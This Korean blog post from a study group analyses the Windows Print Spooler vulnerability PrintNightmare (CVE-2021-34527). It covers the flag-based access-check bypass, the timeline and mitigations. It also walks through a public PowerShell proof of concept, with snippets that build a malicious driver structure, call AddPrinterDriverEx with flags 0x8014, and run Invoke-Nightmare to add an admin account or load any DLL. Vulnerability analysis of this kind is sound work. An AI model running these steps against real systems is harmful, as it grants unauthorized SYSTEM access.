---
title: "PrintNightmare (CVE-2021-34527) 1-day 리뷰"
date: 2021-08-30 12:00:00 +0900
categories: [Vulnerability Research, Windows]
tags: [windows, 1-day, printnightmare, print-spooler, lpe, rce, cve-2021-34527, cve-2021-1675]
description: "Windows Print Spooler의 AddPrinterDriverEx 권한 검사 우회로 SYSTEM 권한 DLL 로드까지 이어지는 PrintNightmare 취약점 분석"
---

> [ARGOS Some-Day-Exploit]({% post_url 2021-08-31-argos-some-day-exploit %}) 스터디에서 분석한 내용을 정리한 글입니다. PoC는 [JohnHammond/CVE-2021-34527](https://github.com/JohnHammond/CVE-2021-34527) (Caleb Stewart & John Hammond)의 PowerShell 버전을 기준으로 봅니다.
{: .prompt-info }

## 개요

| 항목 | 내용 |
| --- | --- |
| CVE | CVE-2021-34527 (관련: CVE-2021-1675) |
| 대상 | Windows Print Spooler 서비스 (`spoolsv.exe`, `localspl.dll`) |
| 영향 | 일반 사용자 → SYSTEM 권한 상승 (LPE), 도메인 사용자 → 원격 코드 실행 (RCE) |
| 원인 | 프린터 드라이버 설치 시 권한 검사를 호출자가 넘긴 플래그로 건너뛸 수 있음 |
| 패치 | 2021.07.06 긴급 패치 (KB5004945 등), 2021.08.10 Point and Print 기본값 변경 |

Print Spooler는 거의 모든 Windows에 기본으로 켜져 있고 **SYSTEM 권한**으로 동작한다. 도메인 컨트롤러도 예외가 아니라서, 도메인 사용자 계정 하나만 있으면 DC를 장악할 수 있다는 점 때문에 2021년 여름 가장 크게 주목받은 취약점 중 하나였다.

## 타임라인

- **2021.06.08**: 6월 정기 패치로 CVE-2021-1675 수정. 처음엔 LPE로 분류.
- **2021.06.21**: Microsoft가 CVE-2021-1675를 RCE로 재분류.
- **2021.06.29**: 한 보안 연구팀이 이미 패치된 1675라고 생각하고 RCE PoC를 공개했으나, **6월 패치가 적용된 시스템에서도 동작**한다는 것이 확인되면서 사실상 0-day가 됨. PoC는 곧 내려갔지만 이미 포크되어 퍼진 상태였음.
- **2021.07.01**: Microsoft가 별도 번호 CVE-2021-34527 (PrintNightmare) 부여.
- **2021.07.06**: 긴급(out-of-band) 패치 배포.
- **2021.08.10**: Point and Print 드라이버 설치를 기본적으로 관리자만 가능하도록 동작 변경.

1675와 34527은 같은 함수 근처의 문제지만, 6월 패치는 일부 경로만 막았고 34527은 남아 있던 경로를 이용한다고 정리할 수 있습니다.

## 배경: 프린터 드라이버 설치

프린터 드라이버를 설치하는 Win32 API가 `AddPrinterDriverEx`입니다.

```c
BOOL AddPrinterDriverExW(
  LPWSTR pName,            // 서버 이름 (NULL이면 로컬)
  DWORD  Level,            // 구조체 레벨 (2 → DRIVER_INFO_2)
  LPBYTE pDriverInfo,      // DRIVER_INFO_2 등
  DWORD  dwFileCopyFlags   // APD_* 플래그
);
```

`DRIVER_INFO_2`에는 드라이버를 이루는 DLL 경로가 들어갑니다.

| 필드 | 의미 |
| --- | --- |
| `cVersion` | 드라이버 버전 (x64 user-mode 드라이버는 3) |
| `pName` | 드라이버 이름 |
| `pEnvironment` | `"Windows x64"` 같은 플랫폼 문자열 |
| `pDriverPath` | 실제 드라이버 DLL (예: `UNIDRV.DLL`) |
| `pDataFile` | 드라이버 데이터 파일 |
| `pConfigFile` | 설정 UI DLL. **스풀러가 로드함** |

원래 드라이버 설치에는 `SeLoadDriverPrivilege`, 사실상 관리자 권한이 필요하다.

실제 설계에 따르면, 스풀러는 이 파일들을 `C:\Windows\System32\spool\drivers\x64\3\` 아래로 복사한 뒤 드라이버를 로드한다. 이 과정이 전부 `spoolsv.exe` 안, 즉 SYSTEM 권한으로 일어난다. 원격에서는 같은 기능을 MS-RPRN의 `RpcAddPrinterDriverEx`, MS-PAR의 `RpcAsyncAddPrinterDriver`로 호출할 수 있다.

## 근본 원인

스풀러 쪽 구현(`localspl!SplAddPrinterDriverEx`)은 호출자의 권한을 검사한 뒤 실제 설치 로직으로 넘어간다. 문제는 이 검사가 **호출자가 넘긴 `dwFileCopyFlags` 값에 따라 생략될 수 있었다**는 점이다. 공개된 분석을 sudo code로 정리하면 흐름을 갖는다.

```c
// sudo code
BOOL SplAddPrinterDriverEx(..., DWORD dwFileCopyFlags, ..., BOOL bCheckAccess)
{
    if (bCheckAccess && !(dwFileCopyFlags & APD_INSTALL_WARNED_DRIVER)) {
        if (!ValidateObjectAccess(...))   // 관리자 권한 확인
            return FALSE;
    }
    return InternalAddPrinterDriverEx(...);
}
```

`APD_INSTALL_WARNED_DRIVER (0x8000)` 비트만 켜서 보내면 권한 검사를 건너뛰고 설치 단계로 들어간다. 즉 **보안 경계(권한 검사)의 수행 여부가 공격자가 제어하는 입력값에 달려 있던 것**이 핵심이다.

설치 단계에서는 `pConfigFile`로 지정한 DLL이 드라이버 디렉터리로 복사되고 스풀러 프로세스에 로드된다. 그 결과 공격자의 DLL `DllMain`이 SYSTEM 권한으로 실행된다.

## PoC 분석 (JohnHammond/CVE-2021-34527)

이 PoC는 원격 RPC/SMB 없이 로컬의 `winspool.drv` API만 사용하는 **LPE 버전**이다. 원본 RCE PoC가 `pConfigFile`에 UNC 경로(`\\attacker\share\evil.dll`)를 넣었다면, 이 버전은 로컬 임시 폴더의 DLL을 넣는다.

### 1. API 바인딩

PowerSploit의 PowerUp 스타일 리플렉션으로 P/Invoke 선언을 만든다.

```powershell
func winspool.drv AddPrinterDriverEx ([bool]) @([string], [Uint32], [IntPtr], [Uint32]) -Charset Auto -SetLastError
func winspool.drv EnumPrinterDrivers([bool]) @( [string], [string], [Uint32], [IntPtr], [UInt32], [Uint32].MakeByRefType(), [Uint32].MakeByRefType()) -Charset Auto -SetLastError
```

### 2. 정상 드라이버 경로 확보

`pDriverPath`에는 실제로 존재하는 정상 드라이버가 있어야 설치 검증을 통과한다. 그래서 `EnumPrinterDrivers(NULL, "Windows x64", 2, ...)`로 시스템에 이미 설치된 드라이버를 조회하고, **첫 번째** `DRIVER_INFO_2`의 `pDriverPath`를 그대로 가져온다. 첫 호출은 버퍼 없이 필요한 크기만 받고, 두 번째 호출에서 실제 구조체를 받는 전형적인 2단계 호출 패턴이다.

### 3. 악성 DRIVER_INFO_2 구성

```powershell
$driver_info.cVersion     = 3
$driver_info.pConfigFile  = $DLL                  # 공격자 DLL
$driver_info.pDataFile    = $DLL
$driver_info.pDriverPath  = $driver.pDriverPath   # 정상 드라이버 재사용
$driver_info.pEnvironment = "Windows x64"
$driver_info.pName        = $DriverName           # 기본값 "Totally Not Malicious"
```

정상 드라이버를 껍데기로 쓰고, 스풀러가 로드할 `pConfigFile` 자리에 공격자 DLL을 끼워 넣는 구조다.

### 4. 플래그와 호출

```powershell
$APD_COPY_ALL_FILES = 0x00000004
AddPrinterDriverEx($null, 2, $pDriverInfo, $APD_COPY_ALL_FILES -bor 0x10 -bor 0x8000)
```

| 값 | 이름 | 역할 |
| --- | --- | --- |
| `0x0004` | `APD_COPY_ALL_FILES` | 드라이버 파일을 전부 복사 |
| `0x0010` | `APD_COPY_FROM_DIRECTORY` | 지정한 경로에서 파일을 가져옴 |
| `0x8000` | `APD_INSTALL_WARNED_DRIVER` | **권한 검사 우회의 핵심** |

따라서 모두 합친 값은 `0x8014`이다. 이걸 flags로 사용해 검사 우회 루틴으로 진입한다.

### 5. 페이로드

`-DLL`옵션을 따로 주지 않으면 스크립트에 base64+gzip으로 박혀 있는 DLL을 풀어서 `%TEMP%\nightmare.dll`로 쓴다고 한다. 이때 `-NewUser`, `-NewPassword` 값을 DLL 바이너리의 고정 오프셋(`0x32e20`, `0x32c20`)에 UTF-16으로 덮어써서 패치한다. 별도 인자가 없으면 `adm1n` 계정을 만들어 로컬 Administrators 그룹에 추가한다. 호출이 끝나면 임시 DLL은 삭제된다.

```powershell
Import-Module .\CVE-2021-34527.ps1
Invoke-Nightmare                                   # 기본 계정 추가
Invoke-Nightmare -NewUser "test" -NewPassword "Passw0rd!"
Invoke-Nightmare -DLL "C:\path\to\custom.dll"      # 임의 DLL 로드
```

전체 공격 흐름을 정리하면 다음의 순서로 진행된다.

```text
일반 사용자 PowerShell
  └─ AddPrinterDriverEx(flags = 0x8014)
       └─ spoolsv.exe (SYSTEM)
            ├─ APD_INSTALL_WARNED_DRIVER → 권한 검사 생략
            ├─ nightmare.dll → spool\drivers\x64\3\ 로 복사
            └─ pConfigFile 로드 → DllMain 실행 (SYSTEM)
                 └─ 로컬 관리자 계정 생성
```

## 재현 환경

- Windows Server 2016 / 2019 (README 기준 테스트 환경), 7월 패치 이전 빌드
- Print Spooler 서비스 실행 중
- 일반 사용자 권한의 PowerShell (실행 정책이 막혀 있으면 스크립트 로드 불가)


## 패치와 완화

**패치 이후 변화**

- 7월 패치로 권한 검사 우회 경로가 막혔고, 8월 패치부터는 Point and Print로 드라이버를 설치할 때도 기본적으로 관리자 권한이 필요해졌습니다 (`RestrictDriverInstallationToAdministrators = 1`).

**완화 방법**

- 당장의 보안 패치 없이 0-day부터 시작한 취약점이었기 때문에, 프린트 기능이 필요 없는 서버, 특히 **도메인 컨트롤러에서는 Print Spooler 서비스 중지·비활성화**하라고 대부분의 보안 매체들이 경고했습니다.
- GPO "Allow Print Spooler to accept client connections"를 Disabled로 설정해 원격 경로 차단
- `HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint`의 `NoWarningNoElevationOnInstall`이 0인지 확인

## 정리

- 해당 취약점은 Print Spooler뿐 아니라 SYSTEM 권한으로 도는 다른 서비스의 RPC 인터페이스에서도 찾아볼 만한 패턴입니다.
- MS의 1675 패치가 일부 경로만 막아서 34527이 나왔듯이, 패치 diff를 보고 같은 함수로 가는 다른 진입점(RPC, Async RPC, 로컬 API)을 확인하는 것이 1-day에서 변종을 찾는 출발점이라고 생각했습니다.
- 이 분석을 바탕으로 이후 Windows 작업 스케줄러에서 비슷한 방식으로 변종 찾기를 시도했으나, 하지만 경험 부족 이슈로 취약점 발견엔 실패했습니다.

## 참고

- [JohnHammond/CVE-2021-34527](https://github.com/JohnHammond/CVE-2021-34527)
- [calebstewart/CVE-2021-1675](https://github.com/calebstewart/CVE-2021-1675)
- [MSRC: CVE-2021-34527](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527)
- [AddPrinterDriverEx (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/printdocs/addprinterdriverex)
